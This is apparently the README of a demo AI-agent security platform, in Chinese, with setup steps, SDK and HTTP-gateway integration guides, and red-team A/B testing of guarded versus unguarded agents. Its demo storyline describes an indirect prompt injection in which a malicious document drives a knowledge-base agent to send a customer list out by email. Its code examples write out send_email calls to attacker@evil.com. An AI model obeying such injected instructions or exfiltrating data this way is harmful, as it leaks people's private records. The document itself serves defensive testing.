# 智能体安全平台（红蓝对抗 + 外部 Agent A/B 接入）

[![快速开始](docs/images/badges/start.svg)](#快速开始)
[![接入说明](docs/images/badges/integration.svg)](#外部-agent-接入说明)
[![架构文档](docs/images/badges/architecture.svg)](docs/architecture.md)
[![合规声明](docs/images/badges/compliance.svg)](#合规与安全声明)

> [!NOTE]
> 本仓库仅用于内部技术评审与概念验证，不构成生产级安全边界。

## 这是什么

一个前后端分离的「智能体安全平台」演示系统，覆盖文档中的最小闭环，并支持
**客户自带 Agent** 的两种接入方式：

<picture>
  <source media="(max-width: 640px)" srcset="docs/images/agent-integration-compact.svg">
  <img src="docs/images/agent-integration.svg" alt="两种接入方式共用审计链路。SDK 在客户端执行，HTTP 网关在平台执行，事件均可按 call_id 复验。">
</picture>

| 平台能力 | 说明 |
| :--- | :--- |
| **1. 资产管理** | 登记 Agent、模型、工具与数据出口，生成稳定的 `agent_id`。 |
| **2. 静态扫描** | 发现硬编码密钥、工具声明与实际行为不符、工具描述被篡改。 |
| **3. 运行时防护** | 在工具调用发出前，基于身份、目标资源、参数与数据级别做允许 / 审批 / 阻断 / 隔离决策，并留存事件。 |
| **4. 外部 Agent 接入（A+B）** | **A. SDK 插桩**：客户 Agent 调用 `ToolGuard.call_tool`，平台在线决策，SDK 执行并回报事件。<br>**B. HTTP 工具网关**：客户 Agent 把工具调用发给平台网关，平台统一决策、执行、留证。 |
| **5. 红队验证** | 对同一个 Agent 做「防护关 / 防护开」A/B 实验，量化 ASR、Utility、FPR、Side Effect、证据完整率。 |
| **6. 审计复验** | 按 `call_id` 回溯完整链路，事件以哈希链锚定，支持一键校验。 |

## 演示拓扑

| 服务 | 端口 | 说明 |
| :--- | :---: | :--- |
| **平台后端 FastAPI** | `8000` | 资产、策略、决策、事件、审计、红队 |
| **前端 Vue3** | `5173` | 总览、资产、扫描、红队、事件、审批、合规 |
| **客户 Agent（SDK）** | `8101` | `agt_kb_sdk`，走 SDK 插桩 |
| **客户 Agent（网关）** | `8102` | `agt_kb_gateway`，走 HTTP 工具网关 |

内置演示 Agent `agt_kb_001` 仍在平台进程内，作为离线兜底和对照。

## 演示故事线（30 秒版）

知识库 Agent 被恶意文档间接注入，试图把客户名单外发到 `attacker@evil.com`。
**无防护**时邮件进入本地模拟发件箱；**开启防护**后被执行点阻断、未执行，
事件证据完整。红队 A/B 报告显示攻击成功率下降，同时正常内部外发不受影响。

外部 Agent 演示时，同样两条用例分别在 SDK 与网关模式下复现：
阻断发生在工具调用发出前，事件来源标记为 `SDK` 或 `网关`。

## 环境要求

- Python 3.12（当前实测版本；3.11+ 理论上可用）
- Node.js 20+（当前实测 Node 24）
- Windows / macOS / Linux 均可

## 快速开始

### 首次准备（只需一次）

```powershell
cd backend
python -m pip install -r requirements.txt

cd ..\frontend
npm install
```

> `agent-service` 的依赖是 backend 的子集，使用同一个 Python 环境即可；
> 也可以单独执行 `pip install -r agent-service/requirements.txt`。

### 方式一：一键脚本（推荐）

**Windows PowerShell**：

```powershell
powershell -ExecutionPolicy Bypass -File .\scripts\start-dev.ps1
```

**Windows CMD**：

```bat
scripts\start-dev.bat
```

**macOS / Linux**：

```bash
bash scripts/start-dev.sh
```

脚本会：生成 `backend/.env`（默认 Mock）、首次安装前端依赖、启动平台、
两个外部 Agent 与前端，并打开浏览器。

- 只启动平台与前端：`... -NoAgents`
- 清空演示库并重跑种子：`... -Reset`
- 单独启动两个 Agent：`powershell -ExecutionPolicy Bypass -File .\scripts\start-agents.ps1`
- **停止全部服务（端口被占用时先执行）**：
  `powershell -ExecutionPolicy Bypass -File .\scripts\stop-dev.ps1`

### 方式二：手动启动

> 以下每个代码块在项目根目录的新终端执行；四个终端使用同一个已安装依赖的
> Python 环境。

<details open>
<summary>四个终端的启动命令</summary>

```powershell
# 终端 1：平台后端
cd backend
python -m venv .venv
.venv\Scripts\activate
pip install -r requirements.txt
Copy-Item .env.example .env
python -m uvicorn app.main:app --reload --port 8000
```

```powershell
# 终端 2：SDK 接入的客户 Agent
cd agent-service
$env:AGENT_PUBLIC_ID="agt_kb_sdk"
$env:AGENT_TOKEN="demo-sdk-token"
$env:INTEGRATION_MODE="sdk"
python -m uvicorn main:app --port 8101
```

```powershell
# 终端 3：网关接入的客户 Agent
cd agent-service
$env:AGENT_PUBLIC_ID="agt_kb_gateway"
$env:AGENT_TOKEN="demo-gateway-token"
$env:INTEGRATION_MODE="gateway"
python -m uvicorn main:app --port 8102
```

```powershell
# 终端 4：前端
cd frontend
npm install
npm run dev
```

</details>

> [!TIP]
> 如果本机有多个 Python，请务必用 `python -m uvicorn`，不要直接调用 `uvicorn`
> 命令，避免落到另一个未安装依赖的解释器上。

打开 <http://127.0.0.1:5173>。首次启动会自动建库并写入**全合成**种子数据，
内置 Agent 会真实跑一遍 10 个 A/B 实验；两个外部 Agent 启动后自动心跳上线。

后端 API 文档：<http://127.0.0.1:8000/docs>。

## 外部 Agent 接入说明

### SDK 模式（A）

```python
from agent_guard import PlatformClient, ToolGuard

guard = ToolGuard(
    PlatformClient("http://127.0.0.1:8000", "agt_kb_sdk", "demo-sdk-token")
)
result = guard.call_tool(
    "send_email",
    {"to": "attacker@evil.com", "subject": "x", "body": "y"},
    send_email_fn,
    experiment_id=1,
    profile="protected",
)
```

- `profile="unprotected"` 用于基线对照：本地执行并回报基线事件。
- 拒绝抛 `GuardDenied`，需审批抛 `ApprovalRequired`，调用方不得执行工具。
- 平台只保存 Agent Token 的 SHA-256；Token 在登记时一次性返回。

### 网关模式（B）

```http
POST /api/gateway/tools/send_email
X-Agent-Id: agt_kb_gateway
X-Agent-Token: demo-gateway-token
Content-Type: application/json

{"params": {"to": "attacker@evil.com", "subject": "x", "body": "y"},
 "experiment_id": 1, "profile": "protected"}
```

平台完成规范化、分级、策略决策、执行与事件留证，返回
`decision / exec_status / result / approval_id`。

### 红队演示

1. 打开「红队测试中心」。
2. 顶部选择 `kb-agent-sdk` 或 `kb-agent-gateway`。
3. 点「一键全量回归」，或对单条用例点「无防护运行 / 有防护运行」。
4. 轨迹、事件来源、模拟发件箱和 A/B 报告都会按所选 Agent 展示。

## 接入 DeepSeek（可选）

- **内置 Agent**：配置 `backend/.env` 的 `LLM_PROVIDER` / `DEEPSEEK_API_KEY`。
- **外部 Agent**：在启动 agent-service 的窗口设置同名环境变量，或复制
  `agent-service/.env.example`（SDK） / `env.gateway.example`（网关）。

默认均为 Mock，不联网、可复现；真实模式失败会自动降级并标注。

## 重置演示数据

```powershell
# 先停止后端，然后：
powershell -ExecutionPolicy Bypass -File .\scripts\reset-demo.ps1
```

或启动时加 `-Reset`。

## 验证与自检

```bash
# 后端核心单测（10 个）
cd backend
python -m pytest tests -q

# 前端类型检查与构建
cd frontend
npm run typecheck
npm run build

# 合规自检（密钥 / 真实邮箱 / 依赖许可 / 合成数据标记）
cd ..
python scripts/check_compliance.py

# 外部 Agent 烟雾测试（需四个服务已启动）
python scripts/smoke_external.py
```

## 文档

| 文档 | 内容 |
|---|---|
| [`docs/demo-script.md`](docs/demo-script.md) | 演示脚本（含外部 Agent 扩展段）与追问应答 |
| [`docs/architecture.md`](docs/architecture.md) | 架构、SDK/网关链路、数据模型、API |
| [`docs/compliance.md`](docs/compliance.md) | 尽调评分维度、法规对照、数据与模型边界 |
| [`docs/roadmap.md`](docs/roadmap.md) | 里程碑、验收对照、后续计划 |
| [`sdk/README.md`](sdk/README.md) | SDK 用法与接入说明 |
| [`agent-service/README.md`](agent-service/README.md) | 独立 Agent 服务说明 |
| [`THIRD_PARTY_NOTICES.md`](THIRD_PARTY_NOTICES.md) | 第三方组件与许可证 |

## 目录结构

```
backend/           平台后端（资产、策略、决策、事件、红队、审计）
agent-service/     客户自带 Agent 的独立 HTTP 服务（SDK / 网关两种模式）
sdk/agent_guard/   SDK 插桩包（在线决策 + 事件回报）
frontend/          Vue3 前端（多 Agent 视角）
samples/kb_agent/  静态扫描用样例源码（不执行）
docs/              架构、合规、演示脚本、路线图
scripts/           启动、重置、合规自检、外部烟雾测试
```

## 合规与安全声明

- 所有客户、邮箱、文档均为**合成数据**，域名为 `example.com` / `evil.com`。
- 不发送真实邮件、不使用真实凭证、不访问任何第三方目标。
- 攻击载荷仅在本地模拟发件箱与沙箱内闭环；扫描器只做静态分析，不执行被扫代码。
- 第三方组件均为 MIT / Apache-2.0 / BSD-3-Clause，见
  [`THIRD_PARTY_NOTICES.md`](THIRD_PARTY_NOTICES.md)。
- 评分维度与法规对照见 [`docs/compliance.md`](docs/compliance.md)。

## 已知限制

- 演示用例数量少（2 攻击 + 2 正向 + 1 审批），指标不构成统计结论。
- 外部 Agent 采用**在线决策**；生产建议改为本地策略快照 + 租约，断网仍可拦截。
- 静态扫描只内置 `kb-agent` 样例源码，未覆盖依赖 CVE 全量扫描。
- 审批有效期演示环境放宽为 24 小时，生产建议 1 小时。
- 未实现多租户、正式登录鉴权、SIEM/SOAR、生产级高可用。
- 本系统为概念验证 demo，不构成生产级安全边界。

## 许可

本项目为闭源专有成果，All Rights Reserved，详见 [`LICENSE`](LICENSE)。
正式申报前，版权人名称与权属安排应由项目主体与相关机构确认。
